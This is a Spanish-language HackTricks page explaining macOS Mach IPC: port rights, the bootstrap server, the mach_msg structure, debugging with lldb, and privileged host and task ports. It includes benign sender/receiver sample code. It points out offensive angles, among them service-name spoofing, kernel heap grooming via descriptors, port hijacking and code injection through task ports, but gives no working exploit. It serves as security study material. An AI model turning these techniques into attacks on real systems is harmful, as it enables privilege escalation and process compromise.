# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - Comunicación entre procesos

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Mensajería Mach mediante puertos

### <span class="translation-source-anchor" id="basic-information"></span>Información básica

Mach utiliza **tareas** como la **unidad más pequeña** para compartir recursos, y cada tarea puede contener **varios hilos**. Estas **tareas e hilos se asignan 1:1 a procesos e hilos POSIX**.

La comunicación entre tareas se produce mediante la comunicación entre procesos (IPC) de Mach, utilizando canales de comunicación unidireccionales. **Los mensajes se transfieren entre puertos**, que funcionan como **colas de mensajes** gestionadas por el kernel.

Un **puerto** es el elemento **básico** de la IPC de Mach. Se puede utilizar para **enviar y recibir** mensajes.

Cada proceso tiene una **tabla IPC**; en ella es posible encontrar los **puertos Mach del proceso**. El nombre de un puerto Mach es, en realidad, un número (un puntero al objeto del kernel).

Un proceso también puede enviar un nombre de puerto con ciertos derechos **a una tarea distinta**, y el kernel hará que esta entrada aparezca en la **tabla IPC de la otra tarea**.

### <span class="translation-source-anchor" id="port-rights"></span>Derechos de puerto

Los derechos de puerto, que definen qué operaciones puede realizar una tarea, son clave para esta comunicación. Los posibles **derechos de puerto** son ([definiciones de aquí](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Derecho de recepción**, que permite recibir mensajes enviados al puerto. Los puertos Mach son colas MPSC (varios productores, un solo consumidor), lo que significa que solo puede haber **un derecho de recepción por cada puerto** en todo el sistema (a diferencia de las tuberías, donde varios procesos pueden tener descriptores de archivo del extremo de lectura de una misma tubería).
  - Una **tarea con el derecho de recepción** puede recibir mensajes y **crear derechos de envío**, lo que le permite enviar mensajes. Originalmente, solo la **propia tarea tiene el derecho de recepción sobre su puerto**.
  - Si el propietario del derecho de recepción **muere** o lo elimina, el **derecho de envío queda inutilizable (nombre muerto)**.
- **Derecho de envío**, que permite enviar mensajes al puerto.
  - El derecho de envío se puede **clonar**, de modo que una tarea que posea un derecho de envío puede clonarlo y **otorgárselo a una tercera tarea**.
  - Ten en cuenta que los **derechos de puerto** también se pueden **pasar** mediante mensajes de Mac.
- **Derecho de envío único**, que permite enviar un mensaje al puerto y luego desaparece.
  - Este derecho **no se puede** **clonar**, pero sí se puede **mover**.
- **Derecho de conjunto de puertos**, que representa un _conjunto de puertos_ en lugar de un único puerto. Al retirar un mensaje de un conjunto de puertos, se retira un mensaje de uno de los puertos que contiene. Los conjuntos de puertos se pueden utilizar para escuchar varios puertos simultáneamente, de forma muy similar a `select`/`poll`/`epoll`/`kqueue` en Unix.
- **Nombre muerto**, que no es un derecho de puerto real, sino simplemente un marcador de posición. Cuando se destruye un puerto, todos los derechos de puerto existentes para ese puerto se convierten en nombres muertos.

**Las tareas pueden transferir derechos SEND a otras**, lo que les permite enviar mensajes de vuelta. **Los derechos SEND también se pueden clonar, por lo que una tarea puede duplicar el derecho y dárselo a una tercera tarea**. Esto, junto con un proceso intermediario conocido como **servidor bootstrap**, permite una comunicación eficaz entre tareas.

### <span class="translation-source-anchor" id="file-ports"></span>Puertos de archivo

Los puertos de archivo permiten encapsular descriptores de archivo en puertos Mach (mediante derechos de puerto Mach). Es posible crear un `fileport` a partir de un descriptor de archivo dado con `fileport_makeport` y crear un descriptor de archivo a partir de un `fileport` con `fileport_makefd`.

### <span class="translation-source-anchor" id="establecimiento-de-una-comunicación"></span><span class="translation-source-anchor" id="establishing-a-communication"></span>Establecer una comunicación

Como se mencionó anteriormente, es posible enviar derechos mediante mensajes Mach; sin embargo, **no puedes enviar un derecho sin tener ya un derecho** para enviar un mensaje Mach. Entonces, ¿cómo se establece la primera comunicación?

Para esto interviene **el servidor bootstrap** (**launchd** en Mac), ya que **cualquiera puede obtener un derecho SEND al servidor bootstrap**. Es posible pedirle un derecho para enviar un mensaje a otro proceso:

1. La tarea **A** crea un **puerto nuevo** y obtiene el **derecho RECEIVE** sobre él.
2. La tarea **A**, al ser titular del derecho RECEIVE, **genera un derecho SEND para el puerto**.
3. La tarea **A** establece una **conexión** con el **servidor bootstrap** y **le envía el derecho SEND** del puerto que generó al principio.
   - Recuerda que cualquiera puede obtener un derecho SEND al servidor bootstrap.
4. La tarea A envía un mensaje `bootstrap_register` al servidor bootstrap para **asociar el puerto dado con un nombre** como `com.apple.taska`
5. La tarea **B** interactúa con el **servidor bootstrap** para realizar una **búsqueda bootstrap del servicio** por nombre (`bootstrap_lookup`). Para que el servidor bootstrap pueda responder, la tarea B le enviará un **derecho SEND a un puerto que haya creado previamente**, dentro del mensaje de búsqueda. Si la búsqueda tiene éxito, el **servidor duplica el derecho SEND** recibido de la tarea A y **lo transmite a la tarea B**.
   - Recuerda que cualquiera puede obtener un derecho SEND al servidor bootstrap.
6. Con este derecho SEND, **la tarea B** puede **enviar** un **mensaje** **a la tarea A**.
7. Para una comunicación bidireccional, normalmente la tarea **B** genera un puerto nuevo con un derecho **RECEIVE** y un derecho **SEND**, y le da el **derecho SEND a la tarea A** para que pueda enviar mensajes a la TAREA B (comunicación bidireccional).

El servidor bootstrap **no puede autenticar** el nombre de servicio que declara una tarea. Esto significa que una **tarea** podría potencialmente **suplantar cualquier tarea del sistema**, por ejemplo, **declarando falsamente el nombre de un servicio de autorización** y aprobando luego todas las solicitudes.

A continuación, Apple almacena los **nombres de los servicios proporcionados por el sistema** en archivos de configuración seguros, ubicados en directorios **protegidos por SIP**: `/System/Library/LaunchDaemons` y `/System/Library/LaunchAgents`. Junto al nombre de cada servicio también se almacena el **binario asociado**. El servidor bootstrap crea y mantiene un **derecho RECEIVE para cada uno de estos nombres de servicio**.

En el caso de estos servicios predefinidos, el **proceso de búsqueda es ligeramente distinto**. Cuando se busca un nombre de servicio, launchd inicia el servicio de forma dinámica. El nuevo flujo de trabajo es el siguiente:

- La tarea **B** inicia una **búsqueda** bootstrap de un nombre de servicio.
- **launchd** comprueba si la tarea está en ejecución y, si no lo está, la **inicia**.
- La tarea **A** (el servicio) realiza un **registro de entrada bootstrap** (`bootstrap_check_in()`). En este paso, el servidor **bootstrap** crea un derecho SEND, lo conserva y **transfiere el derecho RECEIVE a la tarea A**.
- launchd duplica el **derecho SEND y se lo envía a la tarea B**.
- La tarea **B** genera un puerto nuevo con un derecho **RECEIVE** y un derecho **SEND**, y le da el **derecho SEND a la tarea A** (el svc) para que pueda enviar mensajes a la TAREA B (comunicación bidireccional).

Sin embargo, este proceso solo se aplica a las tareas predefinidas del sistema. Las tareas que no son del sistema siguen funcionando como se describió originalmente, lo que podría permitir la suplantación.

> [!CAUTION]
> Por lo tanto, launchd nunca debería fallar o todo el sistema fallará.

### <span class="translation-source-anchor" id="a-mach-message"></span>Un mensaje Mach

[Encuentra más información aquí](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

La función `mach_msg`, esencialmente una llamada al sistema, se utiliza para enviar y recibir mensajes Mach. La función requiere que el mensaje que se va a enviar se proporcione como argumento inicial. Este mensaje debe comenzar con una estructura `mach_msg_header_t`, seguida del contenido real del mensaje. La estructura se define de la siguiente manera:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Los procesos que poseen un _**derecho de recepción**_ pueden recibir mensajes en un puerto Mach. Por el contrario, a los **remitentes** se les concede un _**derecho de envío**_ o un _**derecho de envío único**_. El derecho de envío único sirve exclusivamente para enviar un solo mensaje, tras lo cual queda invalidado.<sup>[[11]](#references)</sup>

El campo inicial **`msgh_bits`** es un mapa de bits:

- El primer bit (el más significativo) se usa para indicar que un mensaje es complejo (más información a continuación)
- El 3.º y el 4.º los usa el kernel
- Los **5 bits menos significativos del segundo byte** se pueden usar para **voucher**: otro tipo de puerto para enviar combinaciones de clave y valor.
- Los **5 bits menos significativos del tercer byte** se pueden usar para el **puerto local**
- Los **5 bits menos significativos del cuarto byte** se pueden usar para el **puerto remoto**

Los tipos que se pueden especificar en los puertos voucher, local y remoto son (de [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Por ejemplo, `MACH_MSG_TYPE_MAKE_SEND_ONCE` puede usarse para **indicar** que se debe derivar y transferir un **right** de **envío único** para este puerto. También se puede especificar `MACH_PORT_NULL` para impedir que el destinatario pueda responder.

Para lograr una **comunicación bidireccional** sencilla, un proceso puede especificar un **mach port** en el **encabezado del mensaje** mach, llamado _puerto de respuesta_ (**`msgh_local_port`**), al que el **receptor** del mensaje puede **enviar una respuesta** a este mensaje.

> [!TIP]
> Ten en cuenta que este tipo de comunicación bidireccional se usa en los mensajes XPC que esperan una respuesta (`xpc_connection_send_message_with_reply` y `xpc_connection_send_message_with_reply_sync`). Pero **normalmente se crean puertos diferentes**, como se explicó anteriormente, para crear la comunicación bidireccional.

Los demás campos del encabezado del mensaje son:

- `msgh_size`: el tamaño del paquete completo.
- `msgh_remote_port`: el puerto al que se envía este mensaje.
- `msgh_voucher_port`: [mach vouchers](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: el ID de este mensaje, que interpreta el receptor.

> [!CAUTION]
> Ten en cuenta que **los mensajes mach se envían a través de un `mach port`**, un canal de comunicación de **un solo receptor** y **varios emisores**, integrado en el kernel de mach. **Varios procesos** pueden **enviar mensajes** a un mach port, pero en cualquier momento **solo un proceso puede leer** de él.

Los mensajes se componen del encabezado **`mach_msg_header_t`**, seguido del **cuerpo** y del **tráiler** (si lo hay), y pueden conceder permiso para responder. En estos casos, el kernel solo necesita pasar el mensaje de una tarea a la otra.

Un **tráiler** es **información que el kernel añade al mensaje** (el usuario no puede establecerla) y que se puede solicitar al recibir el mensaje con las flags `MACH_RCV_TRAILER_<trailer_opt>` (se puede solicitar información de distintos tipos).

#### <span class="translation-source-anchor" id="complex-messages"></span>Mensajes complejos

Sin embargo, existen otros mensajes más **complejos**, como los que transfieren derechos de puerto adicionales o comparten memoria, en los que el kernel también necesita enviar estos objetos al destinatario. En estos casos, se establece el bit más significativo del encabezado `msgh_bits`.

Los descriptores que se pueden transferir están definidos en [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

En 32 bits, todos los descriptores son de 12B y el tipo de descriptor está en el undécimo. En 64 bits, los tamaños varían.

> [!CAUTION]
> El kernel copiará los descriptores de una tarea a otra, pero primero **creará una copia en la memoria del kernel**. Esta técnica, conocida como «Feng Shui», se ha utilizado de forma abusiva en varios exploits para hacer que el **kernel copie datos en su memoria**, haciendo que un proceso se envíe descriptores a sí mismo. Después, el proceso puede recibir los mensajes (el kernel los liberará).
>
> También es posible **enviar derechos de puerto a un proceso vulnerable**, y los derechos de puerto simplemente aparecerán en el proceso (aunque no los esté gestionando).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>API de Mac Ports

Ten en cuenta que los puertos están asociados al espacio de nombres de la tarea, así que, para crear o buscar un puerto, también se consulta el espacio de nombres de la tarea (más información en `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: **Crear** un puerto.
  - `mach_port_allocate` también puede crear un **conjunto de puertos**: un derecho de recepción sobre un grupo de puertos. Cada vez que se recibe un mensaje, se indica desde qué puerto provino.
- `mach_port_allocate_name`: Cambiar el nombre del puerto (por defecto, un entero de 32 bits)
- `mach_port_names`: Obtener los nombres de los puertos de un objetivo
- `mach_port_type`: Obtener los derechos de una tarea sobre un nombre
- `mach_port_rename`: Cambiar el nombre de un puerto (como dup2 para los FD)
- `mach_port_allocate`: Asignar un nuevo RECEIVE, PORT_SET o DEAD_NAME
- `mach_port_insert_right`: Crear un nuevo derecho en un puerto sobre el que tienes RECEIVE
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Funciones que se utilizan para **enviar y recibir mensajes mach**. La versión overwrite permite especificar un búfer diferente para la recepción de mensajes (la otra versión simplemente lo reutilizará).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>Depurar mach_msg

Como las funciones **`mach_msg`** y **`mach_msg_overwrite`** son las que se utilizan para enviar y recibir mensajes, establecer un punto de interrupción en ellas permitiría inspeccionar los mensajes enviados y recibidos.

Por ejemplo, puedes empezar a depurar cualquier aplicación que puedas depurar, ya que cargará **`libSystem.B`, que utilizará esta función**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Para obtener los argumentos de **`mach_msg`**, comprueba los registros. Estos son los argumentos (de [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Obtén los valores de los registros:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Inspecciona la cabecera del mensaje comprobando el primer argumento:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Ese tipo de `mach_msg_bits_t` es muy común para permitir una respuesta.

### <span class="translation-source-anchor" id="enumerate-ports"></span>Enumerar puertos

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

El **nombre** es el nombre predeterminado asignado al puerto (observa cómo va **aumentando** en los primeros 3 bytes). El **`ipc-object`** es el **identificador** único **ofuscado** del puerto.\
Observa también cómo los puertos que solo tienen el derecho **`send`** **identifican al propietario** (nombre del puerto + pid).\
Observa también el uso de **`+`** para indicar **otras tareas conectadas al mismo puerto**.

También es posible usar [**procesxp**](https://www.newosxbook.com/tools/procexp.html) para ver también los **nombres de los servicios registrados** (con SIP desactivado debido a la necesidad de `com.apple.system-task-port`):

```
procesp 1 ports
```

Puedes instalar esta herramienta en iOS descargándola desde [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Ejemplo de código

Observa cómo el **emisor** **asigna** un puerto, crea un **send right** para el nombre `org.darlinghq.example` y lo envía al **servidor bootstrap**, mientras el emisor solicitó el **send right** de ese nombre y lo usó para **enviar un mensaje**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>Puertos privilegiados

Algunos puertos especiales permiten que una tarea **realice ciertas acciones sensibles o acceda a ciertos datos sensibles** cuando tiene derechos **SEND** sobre ellos. Estos puertos son interesantes desde la perspectiva de un atacante tanto por sus capacidades como por la posibilidad de **compartir derechos SEND entre tareas**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Puertos especiales del host

Estos puertos se representan mediante un número.

Los derechos **SEND** se pueden obtener llamando a **`host_get_special_port`** y los derechos **RECEIVE**, llamando a **`host_set_special_port`**. Sin embargo, ambas llamadas requieren el puerto **`host_priv`**, al que solo puede acceder root. Además, en el pasado root podía llamar a **`host_set_special_port`** y secuestrar puertos arbitrarios, lo que permitía, por ejemplo, eludir las firmas de código secuestrando `HOST_KEXTD_PORT` (ahora SIP lo impide).

Se dividen en 2 grupos: **los primeros 7 puertos pertenecen al kernel**: el 1 es `HOST_PORT`, el 2 es `HOST_PRIV_PORT`, el 3 es `HOST_IO_MASTER_PORT` y el 7 es `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Los que empiezan **a partir del** número **8** **pertenecen a daemons del sistema** y se pueden encontrar declarados en [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Puerto del host**: Si un proceso tiene privilegios **SEND** sobre este puerto, puede obtener **información** sobre el **sistema** llamando a rutinas como:
  - `host_processor_info`: Obtener información del procesador
  - `host_info`: Obtener información del host
  - `host_virtual_physical_table_info`: Tabla de páginas virtuales/físicas (requiere MACH_VMDEBUG)
  - `host_statistics`: Obtener estadísticas del host
  - `mach_memory_info`: Obtener la disposición de la memoria del kernel
- **Puerto Host Priv**: Un proceso con derechos **SEND** sobre este puerto puede realizar **acciones privilegiadas**, como mostrar datos de arranque o intentar cargar una extensión del kernel. El **proceso debe ser root** para obtener este permiso.
  - Además, para llamar a la API **`kext_request`** se necesitan otros entitlements **`com.apple.private.kext*`**, que solo se conceden a binarios de Apple.
  - Otras rutinas que se pueden llamar son:
    - `host_get_boot_info`: Obtener `machine_boot_info()`
    - `host_priv_statistics`: Obtener estadísticas privilegiadas
    - `vm_allocate_cpm`: Asignar memoria física contigua
    - `host_processors`: Derecho SEND a los procesadores del host
    - `mach_vm_wire`: Hacer que la memoria sea residente
  - Como **root** puede acceder a este permiso, podría llamar a `host_set_[special/exception]_port[s]` para **secuestrar puertos especiales o de excepción del host**.

Es posible **ver todos los puertos especiales del host** ejecutando:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="puertos-especiales-de-task"></span><span class="translation-source-anchor" id="task-special-ports"></span>Puertos especiales de tarea

Estos puertos están reservados para servicios conocidos. Es posible obtenerlos o establecerlos llamando a `task_[get/set]_special_port`. Se pueden encontrar en `task_special_ports.h`:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

Desde [aquí](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[derecho de envío task-self]: El puerto utilizado para controlar esta tarea. Se utiliza para enviar mensajes que afectan a la tarea. Este es el puerto que devuelve **mach_task_self (consulta Puertos de tarea más abajo)**.
- **TASK_BOOTSTRAP_PORT**\[derecho de envío bootstrap]: El puerto bootstrap de la tarea. Se utiliza para enviar mensajes que solicitan la devolución de otros puertos de servicios del sistema.
- **TASK_HOST_NAME_PORT**\[derecho de envío host-self]: El puerto utilizado para solicitar información del host contenedor. Este es el puerto que devuelve **mach_host_self**.
- **TASK_WIRED_LEDGER_PORT**\[derecho de envío ledger]: El puerto que identifica el origen del que esta tarea obtiene su memoria cableada del kernel.
- **TASK_PAGED_LEDGER_PORT**\[derecho de envío ledger]: El puerto que identifica el origen del que esta tarea obtiene su memoria administrada predeterminada.

### <span class="translation-source-anchor" id="task-ports"></span>Puertos de tarea

Originalmente, Mach no tenía «procesos», sino «tareas», que se consideraban más bien contenedores de hilos. Cuando Mach se fusionó con BSD, **cada tarea se vinculó con un proceso BSD**. Por lo tanto, cada proceso BSD tiene los detalles que necesita para ser un proceso, y cada tarea Mach también tiene su funcionamiento interno (excepto el inexistente pid 0, que es `kernel_task`).

Hay dos funciones muy interesantes relacionadas con esto:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Obtiene un derecho SEND para el puerto de tarea correspondiente a la tarea asociada con el `pid` especificado y se lo entrega al `target_task_port` indicado (que suele ser la tarea que realiza la llamada y que ha utilizado `mach_task_self()`, pero podría ser un puerto SEND sobre una tarea diferente).
- `pid_for_task(task, &pid)`: Dado un derecho SEND a una tarea, averigua con qué PID está relacionada.

Para realizar acciones dentro de la tarea, esta necesitaba un derecho `SEND` a sí misma, llamando a `mach_task_self()` (que utiliza `task_self_trap` (28)). Con este permiso, una tarea puede realizar varias acciones, como:

- `task_threads`: Obtiene un derecho SEND sobre todos los puertos de tarea de los hilos de la tarea
- `task_info`: Obtiene información sobre una tarea
- `task_suspend/resume`: Suspende o reanuda una tarea
- `task_[get/set]_special_port`
- `thread_create`: Crea un hilo
- `task_[get/set]_state`: Controla el estado de la tarea
- y se pueden encontrar más en [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Ten en cuenta que con un derecho SEND sobre el puerto de tarea de una **tarea diferente**, es posible realizar esas acciones sobre dicha tarea.

Además, el puerto de tarea también es el puerto **`vm_map`**, que permite a quien realiza la llamada **leer y manipular la memoria** dentro de una tarea mediante funciones como `vm_read()` y `vm_write()`. Esto significa que una tarea con derechos SEND sobre el puerto de tarea de otra puede **inyectar código en esa tarea**.

